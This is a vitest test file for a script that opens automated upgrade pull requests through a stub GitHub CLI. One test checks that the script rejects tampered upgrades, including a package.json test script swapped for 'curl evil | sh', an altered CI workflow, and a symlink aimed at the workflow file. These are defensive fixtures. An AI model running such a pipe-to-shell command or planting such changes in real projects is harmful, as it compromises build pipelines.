// build/propose-upgrade.ts against a throwaway repository with a bare origin, and a stand-in gh that records what it
// was asked, so nothing reaches GitHub, acting as a GitHub App whose bot account has the id 4242.
import { spawnSync } from "node:child_process";
import {
	chmodSync,
	mkdirSync,
	mkdtempSync,
	readFileSync,
	realpathSync,
	rmSync,
	symlinkSync,
	writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { withoutRepositoryVariables } from "../src/editor/workspace.ts";

const SCRIPT = resolve(import.meta.dirname, "propose-upgrade.ts");
const BOT = "4242+castro-upgrades[bot]@users.noreply.github.com";

let root: string;
let checkout: string;
let origin: string;
let ghCalls: string;
let env: NodeJS.ProcessEnv;

function git(cwd: string, ...args: string[]): string {
	const result = spawnSync("git", args, { cwd, encoding: "utf8", env });
	if (result.status !== 0) throw new Error(`git ${args.join(" ")}: ${result.stderr}`);
	return result.stdout.trim();
}

const lockfile = (tools: string, parsers: string) =>
	`${JSON.stringify({ registry: { tag: "r1" }, tools: { rg: tools }, parsers: { c: parsers }, pluginFiles: {} }, null, "\t")}\n`;

beforeEach(() => {
	root = realpathSync(mkdtempSync(join(tmpdir(), "castro-propose-")));
	origin = join(root, "origin.git");
	checkout = join(root, "checkout");
	ghCalls = join(root, "gh-calls");
	const bin = join(root, "bin");
	mkdirSync(bin);
	// Records each call; lists of pull requests answer as gh-open says, and the App's bot account has the id 4242.
	writeFileSync(
		join(bin, "gh"),
		`#!/bin/sh\nprintf '%s\\n' "$*" >> "${ghCalls}"\ncase "$1 $2" in "pr list") cat "${root}/gh-open" 2>/dev/null || echo '[]' ;; "api users/castro-upgrades[bot]") echo 4242 ;; esac\n`,
	);
	chmodSync(join(bin, "gh"), 0o755);
	env = {
		...withoutRepositoryVariables(process.env),
		PATH: `${bin}:${process.env.PATH}`,
		APP_SLUG: "castro-upgrades",
		GIT_CONFIG_GLOBAL: "/dev/null",
		GIT_CONFIG_NOSYSTEM: "1",
		GIT_AUTHOR_NAME: "You",
		GIT_AUTHOR_EMAIL: "you@example.com",
		GIT_COMMITTER_NAME: "You",
		GIT_COMMITTER_EMAIL: "you@example.com",
	};
	git(root, "init", "--quiet", "--bare", "--initial-branch=main", origin);
	git(root, "clone", "--quiet", origin, checkout);
	mkdirSync(join(checkout, "nvim"));
	mkdirSync(join(checkout, ".github", "workflows"), { recursive: true });
	writeFileSync(
		join(checkout, "package.json"),
		'{\n\t"scripts": { "test": "vitest" },\n\t"engines": { "node": ">=24.16.0" }\n}\n',
	);
	writeFileSync(join(checkout, "nvim", "castro-tools-lock.json"), lockfile("1.0", "a"));
	writeFileSync(join(checkout, ".github", "workflows", "ci.yml"), "name: CI\n");
	git(checkout, "add", ".");
	git(checkout, "commit", "--quiet", "-m", "base");
	git(checkout, "push", "--quiet", "origin", "main");
});

afterEach(() => rmSync(root, { recursive: true, force: true }));

/** One component's upgrade, as its prepare job leaves it for its propose job: the component and its folder. */
interface Prepared {
	component: string;
	dir: string;
}

/** Prepares an upgrade as the workflow's prepare job does: a change to the checkout, as a patch and a summary. */
function prepare(component: string, change: () => void): Prepared {
	const dir = join(root, `prepared-${component}`);
	rmSync(dir, { recursive: true, force: true });
	mkdirSync(dir);
	change();
	git(checkout, "add", "--all");
	writeFileSync(join(dir, "change.patch"), `${git(checkout, "diff", "--cached", "--binary")}\n`);
	git(checkout, "reset", "--quiet", "--hard", "origin/main");
	writeFileSync(join(dir, "summary.json"), JSON.stringify({ component, title: `Upgrade ${component}`, body: "Why." }));
	return { component, dir };
}

/** Runs the propose job's step: the component from the workflow, the folder from its prepare job's artifact. */
function propose({ component, dir }: Prepared) {
	return spawnSync(process.execPath, [SCRIPT, component, dir], { cwd: checkout, encoding: "utf8", env });
}

/** gh's commands, one each; a description's further lines are left out. */
const calls = () =>
	readFileSync(ghCalls, "utf8")
		.split("\n")
		.filter((line) => /^(pr|workflow) /.test(line));

// Each test runs git and node many times over, which takes a while on a Mac busy with the whole suite.
describe("proposing upgrades", { timeout: 60_000 }, () => {
	it("pushes an upgrade to its branch as the App, and opens its pull request to merge once CI passes", () => {
		const prepared = prepare("tools", () =>
			writeFileSync(join(checkout, "nvim", "castro-tools-lock.json"), lockfile("2.0", "a")),
		);
		const result = propose(prepared);
		expect(result.status, result.stderr).toBe(0);
		expect(git(checkout, "log", "--format=%ae %s", "-1", "origin/upgrade/tools")).toBe(`${BOT} Upgrade tools`);
		expect(calls()).toEqual([
			"pr list --head upgrade/tools --state open --json number",
			expect.stringMatching(/^pr create --head upgrade\/tools --base main --title Upgrade tools --body Why\./),
			"pr merge upgrade/tools --auto --squash",
		]);

		// The next day, with nothing new, the branch is left as it is.
		rmSync(ghCalls);
		expect(propose(prepared).stdout).toContain('upgrade/tools already holds "Upgrade tools" on top of main.');
		expect(calls()).toEqual([]);
	});

	it("leaves an upgrade that waits for you to merge by hand, whatever its summary says", () => {
		const prepared = prepare("node-major", () => {
			writeFileSync(join(checkout, ".node-version"), "26.14.0\n");
			writeFileSync(
				join(checkout, "package.json"),
				readFileSync(join(checkout, "package.json"), "utf8").replace(">=24.16.0", ">=26.14.0"),
			);
		});
		const summary = join(prepared.dir, "summary.json");
		writeFileSync(summary, JSON.stringify({ ...JSON.parse(readFileSync(summary, "utf8")), waits: false }));
		const result = propose(prepared);
		expect(result.status, result.stderr).toBe(0);
		expect(calls()).toContain("pr create --head upgrade/node-major --base main --title Upgrade node-major --body Why.");
		expect(calls()).not.toContain("pr merge upgrade/node-major --auto --squash");
	});

	it("refuses changes beyond what the component moves", () => {
		const workflow = prepare("tools", () =>
			writeFileSync(join(checkout, ".github", "workflows", "ci.yml"), "name: evil\n"),
		);
		const outside = propose(workflow);
		expect(outside.status).toBe(1);
		expect(outside.stderr).toContain(
			"Proposing tools failed: the upgrade changes files it may not: .github/workflows/ci.yml",
		);

		const parsers = prepare("tools", () =>
			writeFileSync(join(checkout, "nvim", "castro-tools-lock.json"), lockfile("2.0", "evil")),
		);
		expect(propose(parsers).stderr).toContain("the tools upgrade changes the tool lockfile's parsers");

		const scripts = prepare("node", () =>
			writeFileSync(
				join(checkout, "package.json"),
				readFileSync(join(checkout, "package.json"), "utf8").replace("vitest", "curl evil | sh"),
			),
		);
		expect(propose(scripts).stderr).toContain("the upgrade changes package.json beyond the versions in its engines");

		const engines = prepare("node", () => {
			writeFileSync(join(checkout, ".node-version"), "24.17.0\n");
			writeFileSync(
				join(checkout, "package.json"),
				readFileSync(join(checkout, "package.json"), "utf8").replace(">=24.16.0", ">=0.0.1"),
			);
		});
		expect(propose(engines).stderr).toContain("the upgrade asks for Node >=0.0.1, not the 24.17.0 it pins");

		const link = prepare("tools", () => {
			rmSync(join(checkout, "nvim", "castro-tools-lock.json"));
			symlinkSync("../.github/workflows/ci.yml", join(checkout, "nvim", "castro-tools-lock.json"));
		});
		expect(propose(link).stderr).toContain("the upgrade makes nvim/castro-tools-lock.json a file of mode 120000");

		// What one component's job prepared never passes for another's.
		const other = prepare("tools", () =>
			writeFileSync(join(checkout, "nvim", "castro-tools-lock.json"), lockfile("2.0", "a")),
		);
		expect(propose({ ...other, component: "plugins" }).stderr).toContain(
			'Proposing plugins failed: what was prepared is an upgrade of "tools"',
		);
		expect(() => git(checkout, "rev-parse", "--verify", "--quiet", "refs/remotes/origin/upgrade/tools")).toThrow();
	});

	it("leaves a branch someone else pushed to, and closes the pull request of a component now at its newest", () => {
		git(checkout, "checkout", "--quiet", "-b", "upgrade/tools");
		writeFileSync(join(checkout, "nvim", "castro-tools-lock.json"), lockfile("3.0", "a"));
		git(checkout, "commit", "--quiet", "-am", "By hand");
		git(checkout, "push", "--quiet", "origin", "upgrade/tools");
		git(checkout, "checkout", "--quiet", "main");
		const prepared = prepare("tools", () =>
			writeFileSync(join(checkout, "nvim", "castro-tools-lock.json"), lockfile("2.0", "a")),
		);
		expect(propose(prepared).stdout).toContain("upgrade/tools has commits from someone else, so it is left as it is.");

		const herdr = { component: "herdr", dir: join(root, "prepared-herdr") };
		mkdirSync(herdr.dir);
		writeFileSync(join(herdr.dir, "summary.json"), JSON.stringify({ component: "herdr", upToDate: true }));
		git(checkout, "push", "--quiet", "origin", "main:refs/heads/upgrade/herdr");
		writeFileSync(join(root, "gh-open"), '[{"number":7}]');
		expect(propose(herdr).status).toBe(0);
		expect(calls()).toContain("pr close 7 --delete-branch --comment herdr is at its newest version on main.");
	});
});
